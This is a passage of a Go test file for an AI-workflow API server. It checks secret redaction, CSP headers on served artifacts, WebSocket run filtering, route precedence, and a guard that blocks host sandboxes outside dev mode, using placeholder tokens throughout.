	respDecReq.Header.Set("Authorization", "Bearer test-secret-token-123")
	respDec, err := http.DefaultClient.Do(respDecReq)
	require.NoError(t, err)
	_ = respDec.Body.Close()
	assert.Equal(t, http.StatusOK, respDec.StatusCode)
	require.NotEmpty(t, backend.submitCalls)
	submit := backend.submitCalls[len(backend.submitCalls)-1]
	assert.Equal(t, "postgres", submit.SelectedOption)
	assert.Equal(t, "use postgres 16", submit.AnswerText)

	staleReq, _ := http.NewRequest(http.MethodPost, ts.URL+"/api/v1/decisions/card-stale/respond", strings.NewReader(`{"run_id":"run-n1","node_addr":"`+dynAddr+`","selected_option":"abort_run"}`))
	staleReq.Header.Set("Authorization", "Bearer test-secret-token-123")
	staleResp, err := http.DefaultClient.Do(staleReq)
	require.NoError(t, err)
	_ = staleResp.Body.Close()
	assert.Equal(t, http.StatusConflict, staleResp.StatusCode)

	// 6. Envs & Write-Only Secrets CRUD + 409 on Env/Secret conflict
	putEnv, _ := http.NewRequest(http.MethodPut, ts.URL+"/api/v1/envs", strings.NewReader(`{"scope":"global","name":"SHARED_KEY","value":"plain"}`))
	putEnv.Header.Set("Authorization", "Bearer test-secret-token-123")
	putEnvResp, err := http.DefaultClient.Do(putEnv)
	require.NoError(t, err)
	_ = putEnvResp.Body.Close()
	assert.Equal(t, http.StatusOK, putEnvResp.StatusCode)

	putSecConflict, _ := http.NewRequest(http.MethodPut, ts.URL+"/api/v1/secrets", strings.NewReader(`{"scope":"global","name":"SHARED_KEY","value":"secret"}`))
	putSecConflict.Header.Set("Authorization", "Bearer test-secret-token-123")
	putSecConflictResp, err := http.DefaultClient.Do(putSecConflict)
	require.NoError(t, err)
	_ = putSecConflictResp.Body.Close()
	assert.Equal(t, http.StatusConflict, putSecConflictResp.StatusCode)

	putSecOK, _ := http.NewRequest(http.MethodPut, ts.URL+"/api/v1/secrets", strings.NewReader(`{"scope":"global","name":"API_SECRET","value":"top-secret-plaintext"}`))
	putSecOK.Header.Set("Authorization", "Bearer test-secret-token-123")
	putSecOKResp, err := http.DefaultClient.Do(putSecOK)
	require.NoError(t, err)
	_ = putSecOKResp.Body.Close()
	assert.Equal(t, http.StatusOK, putSecOKResp.StatusCode)

	getSecReq, _ := http.NewRequest(http.MethodGet, ts.URL+"/api/v1/secrets?scope=global", nil)
	getSecReq.Header.Set("Authorization", "Bearer test-secret-token-123")
	getSecResp, err := http.DefaultClient.Do(getSecReq)
	require.NoError(t, err)
	rawSecrets, _ := io.ReadAll(getSecResp.Body)
	_ = getSecResp.Body.Close()
	assert.Equal(t, http.StatusOK, getSecResp.StatusCode)
	assert.NotContains(t, string(rawSecrets), "top-secret-plaintext")
	assert.NotContains(t, string(rawSecrets), `"value"`)
}

func TestArtifacts_ZipPayloadAndCSPHeaders(t *testing.T) {
	srv, backend, store := newTestServer(t, nil)
	ctx := context.Background()

	var zipBuf bytes.Buffer
	zw := zip.NewWriter(&zipBuf)
	fw, err := zw.Create("payload")
	require.NoError(t, err)
	_, err = fw.Write([]byte("<html><body>ok</body></html>"))
	require.NoError(t, err)
	require.NoError(t, zw.Close())

	blobKey := "runs/run-zip/artifacts/art-html.zip"
	_, err = store.Put(ctx, blobKey, bytes.NewReader(zipBuf.Bytes()), "")
	require.NoError(t, err)

	backend.runs["run-zip"] = &run.GetRunStateResp{
		RunID: "run-zip",
		Nodes: []run.NodeRunSummary{{
			CanonicalAddress: "worker.ui",
			Artifacts: []artifact.PublishedArtifact{{
				ID:      "art-html",
				Name:    "preview",
				Type:    "file",
				RelPath: "dist/preview.html",
				BlobKey: blobKey,
			}},
		}},
	}

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	req, _ := http.NewRequest(http.MethodGet, ts.URL+"/api/v1/runs/run-zip/artifacts/art-html/content", nil)
	req.Header.Set("Authorization", "Bearer test-secret-token-123")
	resp, err := http.DefaultClient.Do(req)
	require.NoError(t, err)
	body, _ := io.ReadAll(resp.Body)
	_ = resp.Body.Close()

	assert.Equal(t, http.StatusOK, resp.StatusCode)
	assert.Equal(t, "<html><body>ok</body></html>", string(body))
	assert.Equal(t, expectedCSPHeader, resp.Header.Get("Content-Security-Policy"))
	assert.Equal(t, "nosniff", resp.Header.Get("X-Content-Type-Options"))
	assert.Contains(t, resp.Header.Get("Content-Type"), "text/html")
}

func TestWebSocket_GlobalAndRunFilteredPubSubFanOut(t *testing.T) {
	srv, _, _ := newTestServer(t, nil)
	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	// The overall budget covers dialing, subscriber registration, publishing and reads;
	// it must tolerate a loaded `go test ./...` run where many packages compile in parallel.
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()

	wsBase := "ws" + strings.TrimPrefix(ts.URL, "http") + "/api/v1/ws"
	hdr := http.Header{"Authorization": []string{"Bearer test-secret-token-123"}}

	globalConn, _, err := websocket.Dial(ctx, wsBase, &websocket.DialOptions{HTTPHeader: hdr})
	require.NoError(t, err)
	defer func() { _ = globalConn.Close(websocket.StatusNormalClosure, "") }()

	runAConn, _, err := websocket.Dial(ctx, wsBase+"?run_id=run-a", &websocket.DialOptions{HTTPHeader: hdr})
	require.NoError(t, err)
	defer func() { _ = runAConn.Close(websocket.StatusNormalClosure, "") }()

	type received struct {
		ev  server.WSEvent
		err error
	}
	// Reading must be in flight before Ping below: coder/websocket only processes control
	// frames (and therefore pongs) from inside its read loop, which starts on the first Read.
	readInto := func(c *websocket.Conn) <-chan received {
		ch := make(chan received, 8)
		go func() {
			defer close(ch)
			for {
				_, data, rErr := c.Read(ctx)
				if rErr != nil {
					ch <- received{err: rErr}
					return
				}
				var ev server.WSEvent
				if uErr := json.Unmarshal(data, &ev); uErr != nil {
					ch <- received{err: uErr}
					return
				}
				ch <- received{ev: ev}
			}
		}()
		return ch
	}
	globalEvents := readInto(globalConn)
	runAEvents := readInto(runAConn)

	// The hub registers a subscriber only after the WebSocket handshake completes, and the
	// server's read loop (the only place that answers pings) starts strictly after that
	// registration. A successful Ping therefore proves the subscription is live, so the
	// publishes below cannot be dropped into a not-yet-registered hub.
	pingCtx, pingCancel := context.WithTimeout(ctx, 10*time.Second)
	defer pingCancel()
	require.NoError(t, globalConn.Ping(pingCtx), "global connection must be subscribed")
	require.NoError(t, runAConn.Ping(pingCtx), "run-filtered connection must be subscribed")

	// Publish one event for run-b and one for run-a via Hub / PubSub handler.
	require.NoError(t, srv.HandlePubSubEvent(ctx, runner.EventsTopic, []byte(`{"run_id":"run-b","node_addr":"worker.x","kind":"assistant_message","text":"from-b"}`)))
	require.NoError(t, srv.HandlePubSubEvent(ctx, run.DefaultRunEventsTopic, []byte(`{"run_id":"run-a","status":"RUNNING"}`)))

	next := func(ch <-chan received, label string) server.WSEvent {
		select {
		case r, ok := <-ch:
			require.True(t, ok, "%s: stream closed before the expected event", label)
			require.NoError(t, r.err, label)
			return r.ev
		case <-time.After(10 * time.Second):
			require.FailNow(t, "timed out waiting for an event", label)
			return server.WSEvent{}
		}
	}

	g1 := next(globalEvents, "global subscriber first event")
	g2 := next(globalEvents, "global subscriber second event")
	assert.Equal(t, "run-b", g1.RunID)
	assert.Equal(t, "run-a", g2.RunID)

	a1 := next(runAEvents, "run-filtered subscriber event")
	assert.Equal(t, "run-a", a1.RunID)

	// Ensure the run-filtered subscriber received nothing from run-b.
	select {
	case r := <-runAEvents:
		assert.Fail(t, "run-filtered subscriber must not receive events for another run", "got %+v (err %v)", r.ev, r.err)
	case <-time.After(120 * time.Millisecond):
	}
}

func TestEdgeCases_DirArtifactUIBlockedPathsAndConfigDeletes(t *testing.T) {
	srv, backend, store := newTestServer(t, func(c *server.Config) {
		c.UIHandler = http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte("spa-fallback"))
		})
	})

	// UIHandler must NOT shadow /api/*, /actors/*, or /dapr/* -> still 404!
	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	for _, blocked := range []string{"/actors/RunActor/r1/method/GetRunState", "/dapr/subscribe", "/api/v1/unknown", "/api/v2/foo", "/api"} {
		resp, err := http.Get(ts.URL + blocked)
		require.NoError(t, err)
		_ = resp.Body.Close()
		assert.Equal(t, http.StatusNotFound, resp.StatusCode, "blocked path %s must return 404", blocked)
	}

	// SPA fallback works for normal UI routes.
	uiResp, err := http.Get(ts.URL + "/runs/r1")
	require.NoError(t, err)
	uiBody, _ := io.ReadAll(uiResp.Body)
	_ = uiResp.Body.Close()
	assert.Equal(t, http.StatusOK, uiResp.StatusCode)
	assert.Equal(t, "spa-fallback", string(uiBody))

	// Directory artifact zip with tree/index.html & tree/app.js
	ctx := context.Background()
	var zipBuf bytes.Buffer
	zw := zip.NewWriter(&zipBuf)
	for name, content := range map[string]string{
		"tree/index.html": "<html>index</html>",
		"tree/app.js":     "console.log(1);",
	} {
		fw, cErr := zw.Create(name)
		require.NoError(t, cErr)
		_, cErr = fw.Write([]byte(content))
		require.NoError(t, cErr)
	}
	require.NoError(t, zw.Close())
	_, err = store.Put(ctx, "runs/run-dir/artifacts/art-dir.zip", bytes.NewReader(zipBuf.Bytes()), "")
	require.NoError(t, err)
	backend.runs["run-dir"] = &run.GetRunStateResp{
		RunID: "run-dir",
		Nodes: []run.NodeRunSummary{{
			CanonicalAddress: "worker.ui",
			Artifacts: []artifact.PublishedArtifact{{
				ID:      "art-dir",
				Name:    "site",
				Type:    "directory",
				RelPath: "dist",
				BlobKey: "runs/run-dir/artifacts/art-dir.zip",
			}},
		}},
	}

	reqIdx, _ := http.NewRequest(http.MethodGet, ts.URL+"/api/v1/runs/run-dir/artifacts/art-dir/content", nil)
	reqIdx.Header.Set("Authorization", "Bearer test-secret-token-123")
	respIdx, err := http.DefaultClient.Do(reqIdx)
	require.NoError(t, err)
	idxBody, _ := io.ReadAll(respIdx.Body)
	_ = respIdx.Body.Close()
	assert.Equal(t, http.StatusOK, respIdx.StatusCode)
	assert.Equal(t, "<html>index</html>", string(idxBody))
	assert.Equal(t, expectedCSPHeader, respIdx.Header.Get("Content-Security-Policy"))

	reqJS, _ := http.NewRequest(http.MethodGet, ts.URL+"/api/v1/runs/run-dir/artifacts/art-dir/content?entry=app.js", nil)
	reqJS.Header.Set("Authorization", "Bearer test-secret-token-123")
	respJS, err := http.DefaultClient.Do(reqJS)
	require.NoError(t, err)
	jsBody, _ := io.ReadAll(respJS.Body)
	_ = respJS.Body.Close()
	assert.Equal(t, http.StatusOK, respJS.StatusCode)
	assert.Equal(t, "console.log(1);", string(jsBody))

	// Env/Secret delete cross-kind safety & deletion
	putEnv, _ := http.NewRequest(http.MethodPut, ts.URL+"/api/v1/envs", strings.NewReader(`{"scope":"namespace","namespace":"ns1","name":"ENV_A","value":"1"}`))
	putEnv.Header.Set("Authorization", "Bearer test-secret-token-123")
	r1, err := http.DefaultClient.Do(putEnv)
	require.NoError(t, err)
	_ = r1.Body.Close()
	assert.Equal(t, http.StatusOK, r1.StatusCode)

	delWrongKind, _ := http.NewRequest(http.MethodDelete, ts.URL+"/api/v1/secrets?scope=namespace&namespace=ns1&name=ENV_A", nil)
	delWrongKind.Header.Set("Authorization", "Bearer test-secret-token-123")
	r2, err := http.DefaultClient.Do(delWrongKind)
	require.NoError(t, err)
	_ = r2.Body.Close()
	assert.Equal(t, http.StatusConflict, r2.StatusCode)

	delRight, _ := http.NewRequest(http.MethodDelete, ts.URL+"/api/v1/envs?scope=namespace&namespace=ns1&name=ENV_A", nil)
	delRight.Header.Set("Authorization", "Bearer test-secret-token-123")
	r3, err := http.DefaultClient.Do(delRight)
	require.NoError(t, err)
	_ = r3.Body.Close()
	assert.Equal(t, http.StatusOK, r3.StatusCode)
}

func decodeErrorBody(t *testing.T, body []byte) string {
	t.Helper()
	var payload struct {
		Error string `json:"error"`
	}
	require.NoError(t, json.Unmarshal(body, &payload))
	return payload.Error
}

func testAuthHeader() string {
	return "Bearer " + "test-secret-token-123"
}

func TestRuns_HostSandboxGuardRequiresDevMode(t *testing.T) {
	hostRootPlan := `
source "repo" {
  url    = "https://example.com/repo.git"
  branch = "main"
}
sandbox "dev" {
  runtime = "host"
}
model_provider "gemini" {
  type     = "openai"
  endpoint = "https://generativelanguage.googleapis.com"
  api_key  = "literal-token"
}
harness "copilot" {}
worker "step1" {
  upstream      = source.repo
  model         = "gemini-2.5-pro"
  system_prompt = "hi"
}
`
	nestedHostPlanFiles := map[string]string{
		"main.sofa.hcl": `
source "repo" {
  url    = "https://example.com/repo.git"
  branch = "main"
}
sandbox "sb" {
  runtime = "podman"
  image   = "alpine:latest"
}
model_provider "gemini" {
  type     = "openai"
  endpoint = "https://generativelanguage.googleapis.com"
  api_key  = "literal-token"
}
harness "copilot" {}
worker "step1" {
  upstream      = source.repo
  model         = "gemini-2.5-pro"
  system_prompt = "hi"
}
module "audit" {
  source = "./modules/audit"
  branch = worker.step1.work_branch
}
`,
		"modules/audit/audit.sofa.hcl": `
variable "branch" {
  type = string
}

sandbox "host_child" {
  runtime = "host"
}

source "project" {
  url    = "https://github.com/example/sofa.git"
  branch = "main"
}

worker "check" {
  upstream      = { source = source.project, ref = var.branch }
  model         = "gemini-2.5-pro"
  system_prompt = "check"
}
`,
	}

	postRun := func(t *testing.T, srv *server.Server, runID string, planBytes []byte) (*http.Response, []byte) {
		t.Helper()
		ts := httptest.NewServer(srv.PublicHandler())
		t.Cleanup(ts.Close)
		req, err := http.NewRequest(http.MethodPost, ts.URL+"/api/v1/runs?run_id="+runID, bytes.NewReader(planBytes))
		require.NoError(t, err)
		req.Header.Set("Authorization", testAuthHeader())
		req.Header.Set("Content-Type", "application/octet-stream")
		resp, err := http.DefaultClient.Do(req)
		require.NoError(t, err)
		t.Cleanup(func() { _ = resp.Body.Close() })
		body, err := io.ReadAll(resp.Body)
		require.NoError(t, err)
		return resp, body
	}

	t.Run("default distributed server rejects root host sandbox with 422 and the exact message", func(t *testing.T) {
		srv, backend, store := newTestServer(t, nil)
		resp, body := postRun(t, srv, "run-host-root", buildTestSofaplanBytes(t, hostRootPlan))
		require.Equal(t, http.StatusUnprocessableEntity, resp.StatusCode)
		require.Equal(t, `sandbox runtime "host" requires "sofa server --dev" or "--allow-host-sandbox"`, decodeErrorBody(t, body))
		require.Empty(t, backend.startCalls, "StartRun must NOT be called when the host sandbox guard rejects the plan")
		_, statErr := store.Stat(context.Background(), "runs/run-host-root/plan/plan.sofaplan")
		require.ErrorIs(t, statErr, blob.ErrNotFound)
	})

	t.Run("distributed --allow-host-sandbox accepts root host sandbox", func(t *testing.T) {
		srv, backend, _ := newTestServer(t, func(c *server.Config) {
			c.DevMode = false
			c.AllowHostSandbox = true
		})
		resp, body := postRun(t, srv, "run-host-allowed", buildTestSofaplanBytes(t, hostRootPlan))
		require.Equal(t, http.StatusCreated, resp.StatusCode, string(body))
		require.Len(t, backend.startCalls, 1)
	})

	t.Run("distributed --allow-host-sandbox accepts a nested module host sandbox", func(t *testing.T) {
		srv, backend, _ := newTestServer(t, func(c *server.Config) {
			c.DevMode = false
			c.AllowHostSandbox = true
		})
		resp, body := postRun(t, srv, "run-host-nested-allowed", buildTestSofaplanBytesWithFiles(t, nestedHostPlanFiles))
		require.Equal(t, http.StatusCreated, resp.StatusCode, string(body))
		require.Len(t, backend.startCalls, 1)
	})

	t.Run("non-dev rejects nested module host sandbox with 422", func(t *testing.T) {
		srv, backend, _ := newTestServer(t, nil)
		resp, body := postRun(t, srv, "run-host-nested", buildTestSofaplanBytesWithFiles(t, nestedHostPlanFiles))
		require.Equal(t, http.StatusUnprocessableEntity, resp.StatusCode)
		require.Contains(t, decodeErrorBody(t, body), `sandbox runtime "host" requires "sofa server --dev" or "--allow-host-sandbox"`)
		require.Empty(t, backend.startCalls)
	})

	t.Run("dev mode accepts root host sandbox", func(t *testing.T) {
		srv, backend, _ := newTestServer(t, func(c *server.Config) {
			c.DevMode = true
		})
		resp, body := postRun(t, srv, "run-host-dev", buildTestSofaplanBytes(t, hostRootPlan))
		require.Equal(t, http.StatusCreated, resp.StatusCode, string(body))
		require.Len(t, backend.startCalls, 1)
	})
}

func submitSofaplanRun(t *testing.T, srv *server.Server, runID string, planBytes []byte) (*http.Response, []byte) {
	t.Helper()
	ts := httptest.NewServer(srv.PublicHandler())
	t.Cleanup(ts.Close)
	req, err := http.NewRequest(http.MethodPost, ts.URL+"/api/v1/runs?run_id="+runID, bytes.NewReader(planBytes))
	require.NoError(t, err)
	req.Header.Set("Authorization", testAuthHeader())
	req.Header.Set("Content-Type", "application/octet-stream")
	resp, err := http.DefaultClient.Do(req)
	require.NoError(t, err)
	t.Cleanup(func() { _ = resp.Body.Close() })
	body, err := io.ReadAll(resp.Body)
	require.NoError(t, err)
	return resp, body
}

func TestRuns_HostSandboxViaToolActionRequiresDevMode(t *testing.T) {
	hostRootPlan := `
source "repo" {
  url    = "https://example.com/repo.git"
  branch = "main"
}
sandbox "build" {
  runtime = "podman"
  image   = "alpine:latest"
}
sandbox "dev" {
  runtime = "host"
}
model_provider "gemini" {
  type     = "openai"
  endpoint = "https://generativelanguage.googleapis.com"
  api_key  = "literal-token"
}
harness "copilot" {}
go_tool "list" {
  description = "List"
  source = <<-GO
    import "context"
    type Input struct{}
    type Output string
    func Invoke(context.Context, Input) (ToolResponse[Output], error) { return ToolResponse[Output]{Accepted: true}, nil }
  GO
}
worker "step1" {
  upstream      = source.repo
  sandbox       = sandbox.build
  model         = "gemini-2.5-pro"
  system_prompt = "hi"
}
action "tool" "list" {
  tool    = go_tool.list.id
  sandbox = sandbox.dev
}
`
	t.Run("non-dev rejects host sandbox referenced by a tool action with 422", func(t *testing.T) {
		srv, backend, store := newTestServer(t, nil)
		resp, body := submitSofaplanRun(t, srv, "run-host-action", buildTestSofaplanBytes(t, hostRootPlan))
		require.Equal(t, http.StatusUnprocessableEntity, resp.StatusCode)
		require.Contains(t, decodeErrorBody(t, body), `sandbox runtime "host" requires "sofa server --dev" or "--allow-host-sandbox"`)
		require.Empty(t, backend.startCalls, "StartRun must NOT be called when the host sandbox guard rejects the plan")
		_, statErr := store.Stat(context.Background(), "runs/run-host-action/plan/plan.sofaplan")
		require.ErrorIs(t, statErr, blob.ErrNotFound)
	})

	t.Run("dev mode accepts host sandbox referenced by a tool action", func(t *testing.T) {
		srv, backend, _ := newTestServer(t, func(c *server.Config) {
			c.DevMode = true
		})
		resp, body := submitSofaplanRun(t, srv, "run-host-action-dev", buildTestSofaplanBytes(t, hostRootPlan))
		require.Equal(t, http.StatusCreated, resp.StatusCode, string(body))
		require.Len(t, backend.startCalls, 1)
	})

	t.Run("distributed --allow-host-sandbox accepts host sandbox referenced by a tool action", func(t *testing.T) {
		srv, backend, _ := newTestServer(t, func(c *server.Config) {
			c.DevMode = false
			c.AllowHostSandbox = true
		})
		resp, body := submitSofaplanRun(t, srv, "run-host-action-allowed", buildTestSofaplanBytes(t, hostRootPlan))
		require.Equal(t, http.StatusCreated, resp.StatusCode, string(body))
		require.Len(t, backend.startCalls, 1)
	})
}

func TestRuns_HostSandboxViaToolActionInNestedModuleRequiresDevMode(t *testing.T) {
	nestedHostPlanFiles := map[string]string{
		"main.sofa.hcl": `
source "repo" {
  url    = "https://example.com/repo.git"
  branch = "main"
}
sandbox "sb" {
  runtime = "podman"
  image   = "alpine:latest"
}
model_provider "gemini" {
  type     = "openai"
  endpoint = "https://generativelanguage.googleapis.com"
  api_key  = "literal-token"
}
harness "copilot" {}
worker "step1" {
  upstream      = source.repo
  sandbox       = sandbox.sb
  model         = "gemini-2.5-pro"
  system_prompt = "hi"
}
module "audit" {
  source = "./modules/audit"
}
`,
		"modules/audit/audit.sofa.hcl": `
source "project" {
  url    = "https://github.com/example/sofa.git"
  branch = "main"
}
sandbox "build_child" {
  runtime = "podman"
  image   = "alpine:latest"
}
sandbox "host_child" {
  runtime = "host"
}
go_tool "list" {
  description = "List"
  source = <<-GO
    import "context"
    type Input struct{}
    type Output string
    func Invoke(context.Context, Input) (ToolResponse[Output], error) { return ToolResponse[Output]{Accepted: true}, nil }
  GO
}
worker "check" {
  upstream      = source.project
  sandbox       = sandbox.build_child
  model         = "gemini-2.5-pro"
  system_prompt = "check"
}
action "tool" "list" {
  tool    = go_tool.list.id
  sandbox = sandbox.host_child
}
`,
	}

	srv, backend, _ := newTestServer(t, nil)
	resp, body := submitSofaplanRun(t, srv, "run-host-action-nested", buildTestSofaplanBytesWithFiles(t, nestedHostPlanFiles))
	require.Equal(t, http.StatusUnprocessableEntity, resp.StatusCode)
	require.Contains(t, decodeErrorBody(t, body), `sandbox runtime "host" requires "sofa server --dev" or "--allow-host-sandbox"`)
	require.Empty(t, backend.startCalls)
}

func TestPreflightCollectsToolActionEnvRefs(t *testing.T) {
	actionPlan := `
source "repo" {
  url    = "https://example.com/repo.git"
  branch = "main"
}
sandbox "sb" {
  runtime = "podman"
  image   = "alpine:latest"
}
harness "copilot" {}
action "git_push" "push" {
  env_refs = { GITHUB_TOKEN = "SOFA_TOKEN" }
  config {
    into = "release"
  }
}
`
	planBytes := buildTestSofaplanBytes(t, actionPlan)

	t.Run("action env_refs are required host keys", func(t *testing.T) {
		srv, backend, store := newTestServer(t, nil)
		resp, body := submitSofaplanRun(t, srv, "run-action-preflight", planBytes)
		require.Equal(t, http.StatusUnprocessableEntity, resp.StatusCode)
		var errBody struct {
			Error       string   `json:"error"`
			MissingKeys []string `json:"missing_keys"`
		}
		require.NoError(t, json.Unmarshal(body, &errBody))
		assert.Contains(t, errBody.MissingKeys, "SOFA_TOKEN")
		assert.Empty(t, backend.startCalls, "StartRun must NOT be called when preflight fails")
		_, statErr := store.Stat(context.Background(), "runs/run-action-preflight/plan/plan.sofaplan")
		assert.ErrorIs(t, statErr, blob.ErrNotFound)
	})

	t.Run("supplying the action secret satisfies preflight", func(t *testing.T) {
		srv, backend, _ := newTestServer(t, nil)
		ts := httptest.NewServer(srv.PublicHandler())
		t.Cleanup(ts.Close)

		var mpBuf bytes.Buffer
		mw := multipart.NewWriter(&mpBuf)
		require.NoError(t, mw.WriteField("run_id", "run-action-preflight-ok"))
		require.NoError(t, mw.WriteField("secrets", `{"SOFA_TOKEN":"secret-val"}`))
		fw, err := mw.CreateFormFile("plan", "plan.sofaplan")
		require.NoError(t, err)
		_, err = fw.Write(planBytes)
		require.NoError(t, err)
		require.NoError(t, mw.Close())

		req, err := http.NewRequest(http.MethodPost, ts.URL+"/api/v1/runs", &mpBuf)
		require.NoError(t, err)
		req.Header.Set("Authorization", testAuthHeader())
		req.Header.Set("Content-Type", mw.FormDataContentType())
		resp, err := http.DefaultClient.Do(req)
		require.NoError(t, err)
		defer func() { _ = resp.Body.Close() }()
		body, err := io.ReadAll(resp.Body)
		require.NoError(t, err)
		require.Equal(t, http.StatusCreated, resp.StatusCode, string(body))
		require.Len(t, backend.startCalls, 1)
	})
}

// --- Slice 050c: node detail after_steps projection ---

func getNodeDetailJSON(t *testing.T, ts *httptest.Server, runID, nodeAddr, query string) (int, []byte) {
	t.Helper()
	target := ts.URL + "/api/v1/runs/" + runID + "/nodes/" + url.PathEscape(nodeAddr)
	if query != "" {
		target += "?" + query
	}
	req, err := http.NewRequest(http.MethodGet, target, nil)
	require.NoError(t, err)
	req.Header.Set("Authorization", testAuthHeader())
	resp, err := http.DefaultClient.Do(req)
	require.NoError(t, err)
	defer func() { _ = resp.Body.Close() }()
	body, err := io.ReadAll(resp.Body)
	require.NoError(t, err)
	return resp.StatusCode, body
}

func TestServer_NodeDetailExposesAfterStepsSummary(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)
	const runID = "run-050c"
	backend.runs[runID] = &run.GetRunStateResp{
		RunID:     runID,
		Namespace: "default",
		Status:    run.RunStatusSucceeded,
		Nodes: []run.NodeRunSummary{{
			Address:          "worker.build",
			CanonicalAddress: "worker.build",
			Kind:             "worker",
			Status:           run.StatusSucceeded,
			CurrentEpoch:     1,
			AfterSteps: []run.AfterStepRecord{
				{
					Index:         0,
					Address:       "action.github_pr.upsert_pr",
					Kind:          "action",
					Status:        run.StatusSucceeded,
					UpdatedURL:    "https://github.com/o/r/pull/7",
					UpdatedBranch: "sofa/run/worker-build",
					UpdatedSHA:    "abc123",
				},
				{
					Index:        1,
					Address:      "action.tool.notify",
					Kind:         "action",
					Status:       run.StatusFailed,
					ErrorMessage: "boom",
				},
			},
		}},
	}
	backend.nodes[runID+"\x00worker.build"] = &run.GetNodeStateResp{
		RunID:        runID,
		NodeAddr:     "worker.build",
		CurrentEpoch: 1,
		Status:       run.StatusSucceeded,
	}

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	status, body := getNodeDetailJSON(t, ts, runID, "worker.build", "")
	require.Equal(t, http.StatusOK, status, string(body))

	var detail struct {
		AfterSteps []struct {
			Index         int            `json:"index"`
			Address       string         `json:"address"`
			Kind          string         `json:"kind"`
			Status        run.NodeStatus `json:"status"`
			Output        any            `json:"output"`
			OutputMasked  bool           `json:"output_masked"`
			UpdatedURL    string         `json:"updated_url"`
			UpdatedBranch string         `json:"updated_branch"`
			UpdatedSHA    string         `json:"updated_sha"`
			ErrorMessage  string         `json:"error_message"`
		} `json:"after_steps"`
	}
	require.NoError(t, json.Unmarshal(body, &detail))
	require.Len(t, detail.AfterSteps, 2)

	first := detail.AfterSteps[0]
	assert.Equal(t, 0, first.Index)
	assert.Equal(t, "action.github_pr.upsert_pr", first.Address)
	assert.Equal(t, "action", first.Kind)
	assert.Equal(t, run.StatusSucceeded, first.Status)
	assert.Equal(t, "https://github.com/o/r/pull/7", first.UpdatedURL)
	assert.Equal(t, "sofa/run/worker-build", first.UpdatedBranch)
	assert.Equal(t, "abc123", first.UpdatedSHA)
	assert.Empty(t, first.ErrorMessage)

	second := detail.AfterSteps[1]
	assert.Equal(t, 1, second.Index)
	assert.Equal(t, "action.tool.notify", second.Address)
	assert.Equal(t, run.StatusFailed, second.Status)
	assert.Equal(t, "boom", second.ErrorMessage)
	assert.Empty(t, second.UpdatedURL)
}

func TestServer_NodeDetailOmitsAfterStepsWhenAbsent(t *testing.T) {
	tests := []struct {
		kind        string
		addr        string
		withNodeAct bool
	}{
		{kind: "worker", addr: "worker.build", withNodeAct: true},
		{kind: "merge", addr: "merge.all"},
	}
	for _, tc := range tests {
		t.Run(tc.kind, func(t *testing.T) {
			srv, backend, _ := newTestServer(t, nil)
			const runID = "run-050c-nochain"
			backend.runs[runID] = &run.GetRunStateResp{
				RunID:     runID,
				Namespace: "default",
				Status:    run.RunStatusSucceeded,
				Nodes: []run.NodeRunSummary{{
					Address:          tc.addr,
					CanonicalAddress: tc.addr,
					Kind:             tc.kind,
					Status:           run.StatusSucceeded,
				}},
			}
			if tc.withNodeAct {
				backend.nodes[runID+"\x00"+tc.addr] = &run.GetNodeStateResp{
					RunID:    runID,
					NodeAddr: tc.addr,
					Status:   run.StatusSucceeded,
				}
			}
			ts := httptest.NewServer(srv.PublicHandler())
			defer ts.Close()

			status, body := getNodeDetailJSON(t, ts, runID, tc.addr, "")
			require.Equal(t, http.StatusOK, status, string(body))

			var obj map[string]json.RawMessage
			require.NoError(t, json.Unmarshal(body, &obj))
			_, has := obj["after_steps"]
			assert.False(t, has, "chainless node must not emit after_steps, got: %s", string(body))
		})
	}
}

func TestServer_NodeDetailRedactsSensitiveAfterStepOutput(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)
	const runID = "run-050c-sensitive"

	secretOut, err := run.EncodeWireValue(cty.StringVal("super-secret-value").Mark(golden.SensitiveMark))
	require.NoError(t, err)
	plainOut, err := run.EncodeWireValue(cty.StringVal("ok"))
	require.NoError(t, err)

	backend.runs[runID] = &run.GetRunStateResp{
		RunID:     runID,
		Namespace: "default",
		Status:    run.RunStatusSucceeded,
		Nodes: []run.NodeRunSummary{{
			Address:          "worker.build",
			CanonicalAddress: "worker.build",
			Kind:             "worker",
			Status:           run.StatusSucceeded,
			AfterSteps: []run.AfterStepRecord{
				{Index: 0, Address: "action.tool.secret", Kind: "action", Status: run.StatusSucceeded, Output: &secretOut},
				{Index: 1, Address: "action.tool.plain", Kind: "action", Status: run.StatusSucceeded, Output: &plainOut},
			},
		}},
	}
	backend.nodes[runID+"\x00worker.build"] = &run.GetNodeStateResp{
		RunID:    runID,
		NodeAddr: "worker.build",
		Status:   run.StatusSucceeded,
	}

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	type step struct {
		Index        int  `json:"index"`
		Output       any  `json:"output"`
		OutputMasked bool `json:"output_masked"`
	}
	type detail struct {
		AfterSteps []step `json:"after_steps"`
	}

	status, body := getNodeDetailJSON(t, ts, runID, "worker.build", "")
	require.Equal(t, http.StatusOK, status, string(body))
	assert.NotContains(t, string(body), "super-secret-value", "plaintext sensitive output leaked")

	var masked detail
	require.NoError(t, json.Unmarshal(body, &masked))
	require.Len(t, masked.AfterSteps, 2)
	assert.Equal(t, "<sensitive>", masked.AfterSteps[0].Output)
	assert.True(t, masked.AfterSteps[0].OutputMasked)
	assert.Equal(t, "ok", masked.AfterSteps[1].Output)
	assert.False(t, masked.AfterSteps[1].OutputMasked)

	status, body = getNodeDetailJSON(t, ts, runID, "worker.build", "reveal_sensitive=true")
	require.Equal(t, http.StatusOK, status, string(body))
	assert.Contains(t, string(body), "super-secret-value")

	var revealed detail
	require.NoError(t, json.Unmarshal(body, &revealed))
	require.Len(t, revealed.AfterSteps, 2)
	assert.Equal(t, "super-secret-value", revealed.AfterSteps[0].Output)
	assert.False(t, revealed.AfterSteps[0].OutputMasked)
	assert.Equal(t, "ok", revealed.AfterSteps[1].Output)
}

func TestServer_NodeDetailToleratesUndecodableAfterStepOutput(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)
